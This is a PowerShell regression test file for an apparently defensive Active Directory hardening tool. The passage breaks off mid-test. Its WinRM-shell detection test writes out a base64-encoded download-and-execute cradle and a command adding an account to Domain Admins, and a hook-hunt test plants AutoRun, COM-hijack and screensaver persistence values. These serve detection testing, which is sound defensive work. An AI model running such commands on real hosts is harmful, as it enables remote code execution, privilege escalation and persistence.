<#
  Portable regression tests: run on any Windows machine with Windows PowerShell 5.1, NOT on a live scored DC.
      powershell -ExecutionPolicy Bypass -File .\tests\Test-BulwarkPortable.ps1
  AD, GPO, firewall and account cmdlets are replaced by mocks inside the module, every test uses its own temporary data
  folder (BULWARK_DATA) and only HKCU:\Software\BulwarkTest is written in the registry. Exit code = number of failures.
#>
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
$root = Split-Path -Parent $PSScriptRoot
$script:pass = 0; $script:fail = 0
function T([string]$Name, [scriptblock]$Body) {
    try { $r = & $Body; if ($r -is [array] -and $r.Count -eq 1) { $r = $r[0] }
        if ($r -eq $true) { $script:pass++; Write-Host "PASS $Name" -ForegroundColor Green } else { $script:fail++; Write-Host "FAIL $Name :: $r" -ForegroundColor Red } }
    catch { $script:fail++; Write-Host "FAIL $Name :: EXCEPTION $($_.Exception.Message) (line $($_.InvocationInfo.ScriptLineNumber))" -ForegroundColor Red }
}

function New-TestModule([switch]$Dc) {
    # Fresh module + data folder; optionally make it look like a writable DC matching the profile.
    $env:BULWARK_DATA = Join-Path ([IO.Path]::GetTempPath()) ("bwtest-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Path $env:BULWARK_DATA | Out-Null
    Remove-Module Bulwark -ErrorAction SilentlyContinue
    Import-Module (Join-Path $root 'engine\Bulwark.psd1') -Force -DisableNameChecking
    $m = Get-Module Bulwark
    & $m { $script:DataRootState = 'secure' }   # temp folder: skip the ACL lockdown (needs elevation)
    Mock $m 'Start-Sleep' { }
    Mock $m 'Invoke-BwGpUpdate' { }
    if ($Dc) {
        & $m { $script:BwLocalRole = [ordered]@{ host = 'CCDC-AD'; domainRole = 5; isDC = $true; domain = 'ad.ccdc.test'; ntds = 'Running'; readOnly = $false } }
        Mock $m 'Import-Module' { }
        Mock $m 'Get-ADDomain' { [pscustomobject]@{ DNSRoot = 'ad.ccdc.test'; DomainSID = [pscustomobject]@{ Value = 'S-1-5-21-1-2-3' }; DistinguishedName = 'DC=ad,DC=ccdc,DC=test'; DomainControllersContainer = 'OU=Domain Controllers,DC=ad,DC=ccdc,DC=test'; PDCEmulator = 'ccdc-ad.ad.ccdc.test' } }
        Mock $m 'Get-ADForest' { [pscustomobject]@{ Name = 'ad.ccdc.test' } }
        Mock $m 'Get-ADDomainController' { [pscustomobject]@{ HostName = 'ccdc-ad.ad.ccdc.test'; IsReadOnly = $false } }
        Mock $m 'Get-BwObservedScorers' { @() }
        Mock $m 'Get-BwTeamAdmins' { @() }
    }
    $m
}
function Mock($M, [string]$Name, [scriptblock]$Body) { & $M { param($n, $b) Set-Item -Path "function:script:$n" -Value $b } $Name $Body }
function Set-FakeProbes($M, [bool]$Ok = $true) {
    $global:BwTestProbesOk = $Ok
    Mock $M 'Invoke-BwProbes' { $ok = $global:BwTestProbesOk; [ordered]@{ time = (Get-Date).ToString('o'); passed = $(if ($ok) { 1 } else { 0 }); total = 1; probes = @([ordered]@{ id = 'svc-DNS'; name = 'Service DNS running'; ok = $ok; state = $(if ($ok) { 'pass' } else { 'fail' }) }) } }
}
$regKey = 'HKCU:\Software\BulwarkTest'
function Reset-TestKey { Remove-Item $regKey -Recurse -Force -ErrorAction SilentlyContinue; New-Item $regKey -Force | Out-Null; New-ItemProperty $regKey -Name A -Value 1 -PropertyType DWord | Out-Null }

# ======================================================================== P0-1 passive weak-password check
T 'ID-WEAK-PASSWORDS makes no logon attempt and reports "not assessed" without an offline audit' {
    $m = New-TestModule -Dc
    $global:BwTestLogons = 0
    Mock $m 'Get-ADUser' { @() }
    $r = & $m { Invoke-BwCheckTest (Get-BwCheckDef 'ID-WEAK-PASSWORDS') (Get-BwContext) }
    $src = [IO.File]::ReadAllText((Join-Path $root 'engine\checks\22-weak-passwords.ps1'))
    if ($src -match 'ValidateCredentials|PrincipalContext') { 'the check still contains an online logon call' }
    elseif ($r.status -ne 'info') { "status $($r.status)" } else { $true }
}
T 'ID-WEAK-PASSWORDS reports the offline audit (weak account not changed since) and incomplete coverage' {
    $m = New-TestModule -Dc
    $t = (Get-Date).AddMinutes(-30).ToString('o')
    New-Item -ItemType Directory -Path "$env:BULWARK_DATA\deepscan" -Force | Out-Null
    [IO.File]::WriteAllText("$env:BULWARK_DATA\deepscan\passwords.json", (@{ time = $t; status = 'findings'; findings = @(@{ id = 'WeakPassword'; detail = 'bob, alice' }) } | ConvertTo-Json -Depth 4))
    Mock $m 'Get-BwUsers' { @([pscustomobject]@{ SamAccountName = 'bob'; Enabled = $true; PasswordLastSet = (Get-Date).AddDays(-3) }, [pscustomobject]@{ SamAccountName = 'alice'; Enabled = $true; PasswordLastSet = (Get-Date) }) }
    $r = & $m { Invoke-BwCheckTest (Get-BwCheckDef 'ID-WEAK-PASSWORDS') (Get-BwContext) }
    [IO.File]::WriteAllText("$env:BULWARK_DATA\deepscan\passwords.json", (@{ time = $t; status = 'timeout'; error = 'timed out' } | ConvertTo-Json))
    $r2 = & $m { Invoke-BwCheckTest (Get-BwCheckDef 'ID-WEAK-PASSWORDS') (Get-BwContext) }
    if ($r.status -ne 'fail' -or @($r.data) -join ',' -ne 'bob') { "expected fail for bob only, got $($r.status) $(@($r.data) -join ',')" }
    elseif ($r2.status -ne 'warn' -or $r2.summary -notmatch 'INCOMPLETE') { "timeout not reported as incomplete: $($r2.status) $($r2.summary)" } else { $true }
}

# ======================================================================== P0-2 recoverable fixes
function Add-TestCheck($M, [scriptblock]$Fix) {
    # The fix body is re-created inside the module so it calls module-private helpers (Set-BwReg) like real fixes do.
    & $M { param($src) $f = $ExecutionContext.InvokeCommand.NewScriptBlock($src); $script:Checks.Add(@{ Id = 'TEST-FIX'; Title = 'Test fix'; Category = 'Test'; Severity = 'low'; Phase = 2; Scoring = 'none'; ScoringNote = ''; Attack = @(); Description = ''; Manual = ''; Irreversible = $false; Review = $false; Reboot = $false; FixLabel = 'x'
            Test = { New-BwResult -Status $(if ((Get-ItemProperty 'HKCU:\Software\BulwarkTest' -Name A).A -eq 1) { 'fail' } else { 'pass' }) -Summary 'test' }; Fix = $f }) | Out-Null } $Fix.ToString()
}
T 'mid-fix exception: changes made before the throw are journaled and Undo restores them' {
    $m = New-TestModule -Dc; Set-FakeProbes $m $true; Reset-TestKey
    Add-TestCheck $m { param($Ctx) Set-BwReg 'HKCU:\Software\BulwarkTest' 'A' 2 | Out-Null; Set-BwReg 'HKCU:\Software\BulwarkTest' 'B' 5 | Out-Null; throw 'boom' }
    $e = & $m { Invoke-BwFix 'TEST-FIX' }
    $u = & $m { param($id) Invoke-BwUndo $id } $e.journalId
    $a = (Get-ItemProperty $regKey).A; $b = (Get-ItemProperty $regKey -Name B -ErrorAction SilentlyContinue)
    if ($e.outcome -ne 'error' -or @($e.undo).Count -ne 2) { "outcome $($e.outcome), $(@($e.undo).Count) records" }
    elseif ($u.outcome -ne 'undone' -or $a -ne 1 -or $b) { "undo $($u.outcome) A=$a B=$($b.B)" }
    elseif (@(Get-ChildItem "$env:BULWARK_DATA\inflight" -ErrorAction SilentlyContinue).Count) { 'inflight file left behind' } else { $true }
}
T 'process killed mid-fix: inflight records become an "interrupted" journal entry that Undo can use' {
    $m = New-TestModule -Dc; Reset-TestKey; Set-FakeProbes $m $true
    New-Item -ItemType Directory "$env:BULWARK_DATA\inflight" -Force | Out-Null
    Set-ItemProperty $regKey -Name A -Value 9
    $rec = [ordered]@{ kind = 'reg'; path = $regKey; name = 'A'; existed = $true; old = 1; oldType = 'DWord'; applied = $true }
    [IO.File]::WriteAllText("$env:BULWARK_DATA\inflight\abc123.json", ([ordered]@{ journalId = 'abc123'; checkId = 'LIVE'; title = 'killed fix'; time = (Get-Date).ToString('o'); pid = 999999; pidStart = 'x'; undo = @($rec) } | ConvertTo-Json -Depth 5))
    & $m { Resolve-BwInflight }
    $j = @(& $m { Get-BwJournal }) | Where-Object journalId -eq 'abc123'
    $u = & $m { Invoke-BwUndo 'abc123' }
    if ($j.outcome -ne 'interrupted') { "journal outcome $($j.outcome)" } elseif ((Get-ItemProperty $regKey).A -ne 1) { 'value not restored' } else { $true }
}
T 'failed first undo is kept for retry; the retry succeeds; rolled-back is not claimed on failure' {
    $m = New-TestModule -Dc; Reset-TestKey
    $global:BwTestProbeCalls = 0
    # Probes pass before the fix and fail after it until A is back to 1: forces the scoring guard to roll back.
    Mock $m 'Invoke-BwProbes' { $ok = (Get-ItemProperty 'HKCU:\Software\BulwarkTest' -Name A).A -eq 1; [ordered]@{ passed = [int]$ok; total = 1; probes = @([ordered]@{ id = 'p'; name = 'probe'; ok = $ok; state = 'x' }) } }
    $global:BwFailRestore = 1
    Mock $m 'New-ItemProperty' { param($LiteralPath, $Name, $Value, $PropertyType, [switch]$Force)
        if ($Value -eq 1 -and $global:BwFailRestore -gt 0) { $global:BwFailRestore--; throw 'simulated restore failure' }
        Microsoft.PowerShell.Management\New-ItemProperty -LiteralPath $LiteralPath -Name $Name -Value $Value -PropertyType $PropertyType -Force | Out-Null }
    Add-TestCheck $m { param($Ctx) @{ undo = @(Set-BwReg 'HKCU:\Software\BulwarkTest' 'A' 2); message = 'changed' } }
    $e = & $m { Invoke-BwFix 'TEST-FIX' }
    $first = $e.outcome
    $u = & $m { param($id) Invoke-BwUndo $id } $e.journalId
    if ($first -ne 'rollback-failed') { "first outcome $first (must not claim rolled-back)" }
    elseif ($u.outcome -ne 'undone' -or (Get-ItemProperty $regKey).A -ne 1) { "retry outcome $($u.outcome), A=$((Get-ItemProperty $regKey).A)" } else { $true }
}
T 'existing GPO: overwritten values, audit file and link state are recorded before change' {
    $m = New-TestModule -Dc
    $sys = Join-Path $env:BULWARK_DATA 'SYSVOL'
    $guid = [guid]'11111111-2222-3333-4444-555555555555'
    $audit = Join-Path $sys "ad.ccdc.test\Policies\{$guid}\Machine\Microsoft\Windows NT\Audit"
    New-Item -ItemType Directory $audit -Force | Out-Null; [IO.File]::WriteAllText("$audit\audit.csv", 'old-audit')
    $global:BwGpoGuid = $guid; $global:BwSysvol = $sys; $global:BwLinkSets = @(); $global:BwRegSets = 0
    Mock $m 'Get-GPO' { [pscustomobject]@{ Id = $global:BwGpoGuid; DisplayName = 'Bulwark - DC Hardening'; GpoStatus = 'AllSettingsEnabled' } }
    Mock $m 'Get-GPRegistryValue' { param($Guid, $Key, $ValueName) if ($ValueName -eq 'EnableScriptBlockLogging') { [pscustomobject]@{ Value = 0; Type = 'DWord' } } else { throw 'not found' } }
    Mock $m 'Set-GPRegistryValue' { $global:BwRegSets++ }
    Mock $m 'Get-NetFirewallRule' { @() }
    Mock $m 'New-NetFirewallRule' { }
    Mock $m 'Install-BwScoredRules' { @() }
    Mock $m 'Get-SmbShare' { [pscustomobject]@{ Path = $global:BwSysvol } }
    Mock $m 'Get-ADObject' { [pscustomobject]@{ gPCMachineExtensionNames = ''; versionNumber = 1 } }
    Mock $m 'Set-ADObject' { }
    Mock $m 'auditpol.exe' { 'Machine Name,Policy Target,Subcategory,Subcategory GUID,Inclusion Setting,Exclusion Setting'; 'X,System,Logon,{0CCE9215-69AE-11D9-BED3-505054503030},No Auditing,' }
    Mock $m 'Get-GPInheritance' { [pscustomobject]@{ GpoLinks = @([pscustomobject]@{ GpoId = $global:BwGpoGuid; Enabled = 'True'; Enforced = 'False'; Order = 3 }) } }
    Mock $m 'Set-GPLink' { $global:BwLinkSets += 1 }
    New-Item -ItemType Directory (Join-Path $sys "ad.ccdc.test\Policies\{$guid}") -Force | Out-Null
    $undo = @(& $m { $script:BwPendingUndo = New-Object System.Collections.ArrayList; try { Install-BwHardeningGpo (Get-BwContext) 'DC' } finally { $script:BwPendingUndo = $null } })
    $kinds = @($undo | ForEach-Object { $_.kind })
    $rv = @($undo | Where-Object { $_.kind -eq 'gpo-regvalue' -and $_.valueName -eq 'EnableScriptBlockLogging' })[0]
    $ls = @($undo | Where-Object kind -eq 'gpo-link-state')[0]
    $af = @($undo | Where-Object kind -eq 'gpo-file')[0]
    if ($kinds -contains 'gpo-created') { 'treated an existing GPO as new' }
    elseif (!$rv -or !$rv.existed -or $rv.old -ne 0) { 'overwritten registry value not recorded with its old value' }
    elseif (!$ls -or $ls.order -ne 3 -or $ls.enforced -ne 'False') { 'link state not recorded' }
    elseif (!$af -or [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($af.old)) -ne 'old-audit') { 'old audit.csv not recorded' }
    elseif (!@($kinds | Where-Object { $_ -eq 'gpo-fwrule-created' }).Count) { 'rules added to the existing GPO not recorded' }
    elseif (@($undo | Where-Object { $_.applied -ne $true }).Count) { 'records not marked applied' } else { $true }
}
T 'missing probe: an expected probe that no longer reports counts as a regression' {
    $m = New-TestModule
    $r = & $m {
        $pre = @{ probes = @(@{ id = 'acct-svc'; name = 'Scoring account usable'; ok = $true }, @{ id = 'svc-DNS'; name = 'DNS'; ok = $true }) }
        $post = @{ probes = @(@{ id = 'svc-DNS'; name = 'DNS'; ok = $true }) }
        @(Compare-BwProbes $pre $post)
    }
    $exp = @(& $m { $c = Get-BwContext; $c.Profile | Add-Member configuredScoringAccounts @('svc-ccdc-scoring') -Force; Get-BwExpectedProbes $c } | ForEach-Object { $_.id })
    $r = @($r)
    if ($r.Count -ne 1 -or $r[0].state -ne 'missing') { "regressions: $($r | ConvertTo-Json -Compress)" } elseif ($exp -notcontains 'acct-svc-ccdc-scoring' -or $exp -notcontains 'fw-icmp') { "expected ids: $($exp -join ',')" } else { $true }
}

T 'firewall address matching: CIDR prefix, dotted mask, range, mapped IPv6, keyword' {
    $m = New-TestModule
    & $m {
        $cases = @(@('10.1.2.3', '10.0.0.0/8', $true), @('192.0.2.1', '198.51.100.0/24', $false), @('198.51.100.9', '198.51.100.0/24', $true), @('10.2.2.3', '10.1.0.0/255.255.0.0', $false),
            @('10.1.9.9', '10.1.0.0/255.255.0.0', $true), @('10.0.0.7', '10.0.0.5-10.0.0.9', $true), @('10.0.0.10', '10.0.0.5-10.0.0.9', $false), @('::ffff:192.0.2.1', '192.0.2.1', $true), @('192.0.2.1', 'LocalSubnet', $true), @('192.0.2.1', '0.0.0.0/0', $true))
        $bad = @(foreach ($c in $cases) { if ((Test-BwAddrInRule $c[0] @($c[1])) -ne $c[2]) { "$($c[0]) in $($c[1]) expected $($c[2])" } })
        if ($bad.Count) { $bad -join '; ' } else { $true }
    }
}

# ======================================================================== P0-5 target validation
T 'RSAT member server: AD answers but Bulwark refuses changes' {
    $m = New-TestModule
    & $m { $script:BwLocalRole = $null }
    Mock $m 'Get-CimInstance' { param($ClassName) if ("$ClassName$args" -match 'Win32_ComputerSystem') { [pscustomobject]@{ DomainRole = 3; Domain = 'ad.ccdc.test'; Name = 'MEMBER01' } } }
    Mock $m 'Get-Service' { throw 'no NTDS' }
    Mock $m 'Import-Module' { }
    Mock $m 'Get-ADDomain' { [pscustomobject]@{ DNSRoot = 'ad.ccdc.test'; DomainSID = [pscustomobject]@{ Value = 'S-1-5-21-1' } } }
    Mock $m 'Get-ADForest' { [pscustomobject]@{} }
    $c = & $m { Get-BwContext }
    $threw = $false; try { & $m { Invoke-BwFix 'FW-PROFILES' } } catch { $threw = $_.Exception.Message -match 'not a domain controller' }
    if ($c.IsDC -or $c.Target.canChange) { "IsDC=$($c.IsDC) canChange=$($c.Target.canChange)" } elseif (!$threw) { 'Invoke-BwFix did not refuse' } else { $true }
}
T 'profile mismatch blocks changes until the host is accepted' {
    $m = New-TestModule -Dc
    & $m { $script:BwLocalRole.host = 'OTHER-DC' }
    $before = (& $m { Get-BwContext }).Target
    & $m { Set-BwTargetAccepted } | Out-Null
    $after = (& $m { Get-BwContext }).Target
    if ($before.canChange -or $before.match) { 'mismatch not detected' } elseif (!$after.canChange -or !$after.accepted) { 'accept did not enable changes' } else { $true }
}

# ======================================================================== P0-4 account policy
function Set-TestUsers($M) {
    $since = (Get-Date).AddHours(-1)
    Mock $M 'Get-ADUser' {
        param($Identity, $Filter, $LDAPFilter, $Properties, $Server)
        $mk = { param($n, $created, $spn) [pscustomobject]@{ SamAccountName = $n; Name = $n; Enabled = $true; adminCount = 0; whenCreated = $created; PasswordLastSet = (Get-Date).AddDays(-9); servicePrincipalName = $spn; Description = '' } }
        @((& $mk 'svc-backup' (Get-Date) @('MSSQLSvc/x')), (& $mk 'newuser' (Get-Date) @()), (& $mk 'svc-ccdc-scoring' (Get-Date).AddDays(-30) @()), (& $mk 'olduser' (Get-Date).AddDays(-30) @()), (& $mk $env:USERNAME (Get-Date).AddDays(-30) @()), (& $mk 'krbtgt' (Get-Date).AddDays(-300) @()))
    }
    Mock $M 'Get-CimInstance' { @() }
    & $M { param($s) Write-BwJson ([ordered]@{ start = $s.ToString('o') }) (Get-BwPath 'session.json') } $since
}
T 'service-style account created after drop flag IS selected by default (a name or SPN alone does not protect a new account)' {
    $m = New-TestModule -Dc; Set-TestUsers $m
    $p = @(& $m { Get-BwAccountPolicy (Get-BwContext) })
    $svc = $p | Where-Object user -eq 'svc-backup'; $new = $p | Where-Object user -eq 'newuser'; $sc = $p | Where-Object user -eq 'svc-ccdc-scoring'; $me = $p | Where-Object user -eq $env:USERNAME
    if (!$svc.default -or $svc.explicit -or !$svc.isNew) { "svc-backup default=$($svc.default) explicit=$($svc.explicit) isNew=$($svc.isNew)" }
    elseif (!$new.default) { 'plain new account not selected by default' } elseif ($sc.default) { 'scoring account selected' } elseif ($me.default -or !$me.explicit) { 'current user not explicit-only (must never be in the default set)' } else { $true }
}
T 'rotation enforces the policy server-side and writes the recovery ledger before each reset' {
    $m = New-TestModule -Dc; Set-TestUsers $m
    $global:BwResets = @(); $global:BwLedgerAtReset = @()
    Mock $m 'Get-BwDataRootExposure' { @() }
    Mock $m 'Set-ADAccountPassword' { param($Identity, [switch]$Reset, $NewPassword, $Server)
        $txt = (Get-ChildItem "$env:BULWARK_DATA\secrets" -Filter 'rotation-*.jsonl' | ForEach-Object { Get-Content $_.FullName -Raw }) -join ''
        $global:BwLedgerAtReset += [bool]($txt -match "`"user`":`"$Identity`",`"password`"")
        $global:BwResets += "$Identity" }
    $r = & $m { Invoke-BwPasswordRotation -Users @('svc-backup', 'olduser', 'svc-ccdc-scoring', $env:USERNAME) }
    $first = @($global:BwResets)
    $global:BwResets = @()
    $r2 = & $m { Invoke-BwPasswordRotation -Users @('svc-ccdc-scoring') -Acknowledge @('svc-ccdc-scoring') }
    if (($first -join ',') -ne 'svc-backup,olduser') { "reset without acknowledgement: $($first -join ',')" }
    elseif (@($r.excluded).Count -ne 2) { "excluded: $(@($r.excluded) -join ' | ')" }
    elseif (($global:BwResets -join ',') -ne 'svc-ccdc-scoring') { 'acknowledged account not reset' }
    elseif ($global:BwLedgerAtReset -contains $false) { 'password was not on disk before the reset' } else { $true }
}
T 'rotation stops (no reset) when the new password cannot be saved' {
    $m = New-TestModule -Dc; Set-TestUsers $m
    $global:BwResets = @()
    Mock $m 'Get-BwDataRootExposure' { @() }
    Mock $m 'Set-ADAccountPassword' { $global:BwResets += 'x' }
    Mock $m 'Write-BwDurableLine' { throw 'There is not enough space on the disk.' }
    $r = & $m { Invoke-BwPasswordRotation -Users @('olduser', 'newuser') }
    if ($global:BwResets.Count) { 'an account was reset without a saved password' } elseif (@($r.notAttempted).Count -ne 2) { "notAttempted $(@($r.notAttempted) -join ',')" } else { $true }
}

T 'WinRM shells are judged by behaviour: a quick plain check is kept, the scorer address or a scoring account does not protect a shell' {
    $m = New-TestModule -Dc
    Mock $m 'Get-BwScorerIps' { @('203.0.113.50') }
    $r = & $m {
        $c = Get-BwContext
        $enc = { param($t) [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($t)) }
        $p = { param($id, $parent, $name, $cl) [pscustomobject]@{ ProcessId = $id; ParentProcessId = $parent; Name = $name; CommandLine = $cl } }
        # Scorer-like: 4 seconds old, ran "hostname" through an encoded PowerShell child.
        $q = @{ 100 = (& $p 100 4 'winrshost.exe' 'winrshost.exe'); 101 = (& $p 101 100 'powershell.exe' "powershell -EncodedCommand $(& $enc '$ProgressPreference = ''SilentlyContinue'';hostname')") }
        $quick = Test-BwScorerShell $c @{ kind = 'WinRM'; user = 'CCDC\kiosk3'; clientIp = '10.9.9.9'; shell = [pscustomobject]@{ ShellRunTime = 'P0DT0H0M4S'; ProcessId = 100 }; procs = $q }
        # Same address as the scorer and a configured scoring account, but open 25 minutes: not the scorer.
        $long = Test-BwScorerShell $c @{ kind = 'WinRM'; user = 'CCDC\svc-ccdc-scoring'; clientIp = '203.0.113.50'; shell = [pscustomobject]@{ ShellRunTime = 'P0DT0H25M0S'; ProcessId = 200 }; procs = @{} }
        # Seconds old, scorer address, but it downloads and runs code: not the scorer.
        $d = @{ 300 = (& $p 300 4 'winrshost.exe' 'winrshost.exe'); 301 = (& $p 301 300 'powershell.exe' "powershell -enc $(& $enc 'IEX (New-Object Net.WebClient).DownloadString(''http://x/a'')')") }
        $dl = Test-BwScorerShell $c @{ kind = 'WinRM'; user = 'CCDC\kiosk3'; clientIp = '203.0.113.50'; shell = [pscustomobject]@{ ShellRunTime = 'P0DT0H0M6S'; ProcessId = 300 }; procs = $d }
        # Seconds old but adds a Domain Admin: not the scorer.
        $a = @{ 400 = (& $p 400 4 'winrshost.exe' 'winrshost.exe'); 401 = (& $p 401 400 'cmd.exe' 'cmd /c net group "Domain Admins" rt.evil /add /domain') }
        $add = Test-BwScorerShell $c @{ kind = 'WinRM'; user = 'CCDC\kiosk3'; shell = [pscustomobject]@{ ShellRunTime = 'P0DT0H0M3S'; ProcessId = 400 }; procs = $a }
        @($quick, $long, $dl, $add)
    }
    if (!$r[0]) { 'quick plain scoring check not kept' } elseif ($r[1]) { "long-lived shell kept because of address/account: $($r[1])" } elseif ($r[2]) { "download cradle kept: $($r[2])" } elseif ($r[3]) { "admin-adding shell kept: $($r[3])" } else { $true }
}

T 'hook hunt: file verdicts give certainty (Microsoft-signed weak, script/missing/user-writable strong)' {
    $m = New-TestModule
    $tmp = Join-Path $env:TEMP 'bw-evil.ps1'; Set-Content $tmp 'x'
    $r = & $m { param($t) @((Get-BwFileVerdict 'notepad.exe').certainty, (Get-BwFileVerdict "`"$t`" -x").certainty, (Get-BwFileVerdict 'C:\nope\gone.exe').certainty, (Resolve-BwReferencedPath '%windir%\system32\cmd.exe /c x')) } $tmp
    Remove-Item $tmp
    if ($r[0] -ne 'weak' -or $r[1] -ne 'strong' -or $r[2] -ne 'strong' -or $r[3] -notmatch 'cmd\.exe$') { "verdicts: $($r -join ', ')" } else { $true }
}
T 'hook hunt: per-user cmd AutoRun, COM hijack of a machine class and screensaver are found with certainty; Fix and Undo work' {
    $m = New-TestModule -Dc; Set-FakeProbes $m $true
    $h = 'HKCU:\Software\BulwarkTest\hive'
    Remove-Item 'HKCU:\Software\BulwarkTest' -Recurse -Force -ErrorAction SilentlyContinue
    New-Item "$h\Software\Microsoft\Command Processor" -Force | Out-Null
    New-ItemProperty "$h\Software\Microsoft\Command Processor" -Name AutoRun -Value "$env:TEMP\x.bat" | Out-Null
    $clsid = '{0002DF01-0000-0000-C000-000000000046}'   # InternetExplorer.Application exists machine-wide
    New-Item "$h\Software\Classes\CLSID\$clsid\InprocServer32" -Force | Out-Null
    Set-Item "$h\Software\Classes\CLSID\$clsid\InprocServer32" -Value "$env:TEMP\evil.dll"
    New-Item "$h\Control Panel\Desktop" -Force | Out-Null
    New-ItemProperty "$h\Control Panel\Desktop" -Name 'SCRNSAVE.EXE' -Value "$env:TEMP\x.scr" | Out-Null
    Mock $m 'Get-BwUserHives' { @([pscustomobject]@{ sid = 'S-1-5-21-test'; name = 'TEST\user'; root = 'HKCU:\Software\BulwarkTest\hive' }) }
    Mock $m 'bitsadmin.exe' { }
    $f = @(& $m { Find-BwCodeHooks } | Where-Object { $_.where -like 'TEST\user*' })
    $kinds = @($f | ForEach-Object hunt)
    $machineClass = Test-Path "HKLM:\SOFTWARE\Classes\CLSID\$clsid"
    $e = & $m { Invoke-BwFix 'PERSIST-HOOKS' }
    $gone = $null -eq (Get-ItemProperty "$h\Software\Microsoft\Command Processor" -Name AutoRun -ErrorAction SilentlyContinue) -and $null -eq (Get-ItemProperty "$h\Control Panel\Desktop" -Name 'SCRNSAVE.EXE' -ErrorAction SilentlyContinue)
    $u = & $m { param($j) Invoke-BwUndo $j } $e.journalId
    $back = "$((Get-ItemProperty "$h\Software\Microsoft\Command Processor" -Name AutoRun -ErrorAction SilentlyContinue).AutoRun)" -eq "$env:TEMP\x.bat"
    Remove-Item 'HKCU:\Software\BulwarkTest' -Recurse -Force -ErrorAction SilentlyContinue
    if ($kinds -notcontains 'cmd AutoRun' -or $kinds -notcontains 'screensaver hijack' -or ($machineClass -and $kinds -notcontains 'per-user COM hijack')) { "found: $($kinds -join ', ')" }
    elseif (@($f | Where-Object { $_.hunt -eq 'cmd AutoRun' -and $_.certainty -ne 'strong' }).Count) { 'AutoRun not strong' }
    elseif (!$gone) { "fix did not remove the hooks ($($e.outcome): $($e.message))" } elseif (!$back -or $u.outcome -ne 'undone') { "undo $($u.outcome)" } else { $true }
}

# ======================================================================== P0-3 krbtgt workflow
function Set-TestKrbtgt($M) {
    $old = (Get-Date).AddDays(-30).ToFileTimeUtc()
    $global:BwKdc = @{ 'dc1' = [int64]$old; 'dc2' = [int64]$old }; $global:BwKResets = 0
    Mock $M 'Get-BwDcHosts' { 'dc1', 'dc2' }
    Mock $M 'Get-BwPwdStamp' { param($Sam, $Server) if ($Server -eq $env:COMPUTERNAME) { $global:BwKdc['dc1'] } else { $global:BwKdc[$Server] } }
    Mock $M 'Set-ADAccountPassword' { $global:BwKResets++; $global:BwKdc['dc1'] = [int64]((Get-Date).ToFileTimeUtc() + $global:BwKResets) }
    Mock $M 'repadmin.exe' { }
    Mock $M 'Get-BwKerberosPolicy' { [ordered]@{ maxTicketHours = 10; clockSkewMinutes = 5; source = 'test' } }
}
T 'krbtgt: partial replication is resumed without repeating the completed reset' {
    $m = New-TestModule -Dc; Set-TestKrbtgt $m
    $a = & $m { Invoke-BwKrbtgtStep (Get-BwContext) $false 0 }      # reset 1, dc2 behind
    $b = & $m { Invoke-BwKrbtgtStep (Get-BwContext) $false 0 }      # still behind: must NOT reset again
    $global:BwKdc['dc2'] = $global:BwKdc['dc1']
    $c = & $m { Invoke-BwKrbtgtStep (Get-BwContext) $false 0 }      # replicated: reset 2 not due yet
    $d = & $m { Invoke-BwKrbtgtStep (Get-BwContext) $true 0 }       # accelerated incident decision: reset 2 now
    if ($a.state -ne 'waiting-replication' -or $b.state -ne 'waiting-replication' -or $global:BwKResets -ne 2) { "states $($a.state)/$($b.state)/$($c.state)/$($d.state), resets $global:BwKResets" }
    elseif ($c.state -ne 'scheduled' -or !$c.due) { "round 2 not scheduled by ticket lifetime: $($c.state)" }
    elseif ($d.state -ne 'waiting-replication') { "accelerated step: $($d.state)" } else { $true }
}
T 'krbtgt: the previous reset is never accepted as proof of the next one' {
    $m = New-TestModule -Dc; Set-TestKrbtgt $m
    & $m { Invoke-BwKrbtgtStep (Get-BwContext) $false 0 } | Out-Null      # reset 1; dc2 behind
    $global:BwKdc['dc2'] = $global:BwKdc['dc1']                              # dc2 now has reset 1
    $r = & $m { Invoke-BwKrbtgtStep (Get-BwContext) $true 0 }            # confirms reset 1, runs reset 2; dc2 still shows reset 1
    if ($r.state -ne 'waiting-replication') { "reset 2 accepted with dc2 showing reset 1: $($r.state)" } else { $true }
}
T 'krbtgt: crash between recording and resetting is resolved from AD, not repeated' {
    $m = New-TestModule -Dc; Set-TestKrbtgt $m
    $before = $global:BwKdc['dc1']
    $now = (Get-Date).ToFileTimeUtc(); $global:BwKdc['dc1'] = $now; $global:BwKdc['dc2'] = $now   # the reset DID happen before the crash
    & $m { param($b) Save-BwKrbtgtWorkflow ([ordered]@{ started = (Get-Date).ToString('o'); complete = $false; rounds = @([ordered]@{ round = 1; state = 'resetting'; before = $b; time = (Get-Date).ToString('o') }) }) } $before
    $r = & $m { Invoke-BwKrbtgtStep (Get-BwContext) $false 0 }
    if ($global:BwKResets -ne 0) { "reset again after the crash ($global:BwKResets)" } elseif ($r.state -ne 'scheduled') { "state $($r.state)" } else { $true }
}

# ======================================================================== P1/P2 storage, tools, release
T 'concurrent writers (2 processes x 40) lose no line and no locked update' {
    $data = Join-Path ([IO.Path]::GetTempPath()) ("bwcc-" + [guid]::NewGuid().ToString('N').Substring(0, 8)); New-Item -ItemType Directory $data | Out-Null
    $w = Join-Path $data 'writer.ps1'
    Set-Content $w @"
`$env:BULWARK_DATA = '$data'
Import-Module '$root\engine\Bulwark.psd1' -DisableNameChecking
`$m = Get-Module Bulwark
& `$m { `$script:DataRootState = 'secure'
  for (`$i = 0; `$i -lt 40; `$i++) {
    Add-BwLine (Join-Path '$data' 'lines.jsonl') ('{"pid":' + `$PID + ',"i":' + `$i + '}')
    Invoke-BwLocked 'counter' { `$p = Join-Path '$data' 'counter.json'; `$c = Read-BwJson `$p; `$n = if (`$c) { [int]`$c.n } else { 0 }; Write-BwJson @{ n = `$n + 1 } `$p }
  } }
"@
    $ps = @(1..2 | ForEach-Object { Start-Process powershell.exe -ArgumentList '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', $w -PassThru -WindowStyle Hidden })
    $ps | ForEach-Object { $_.WaitForExit(120000) | Out-Null }
    $lines = @(Get-Content (Join-Path $data 'lines.jsonl') | Where-Object { $_ })
    $bad = @($lines | Where-Object { try { $null = $_ | ConvertFrom-Json; $false } catch { $true } })
    $n = (Get-Content (Join-Path $data 'counter.json') -Raw | ConvertFrom-Json).n
    $tmp = @(Get-ChildItem $data -Filter '*.tmp')
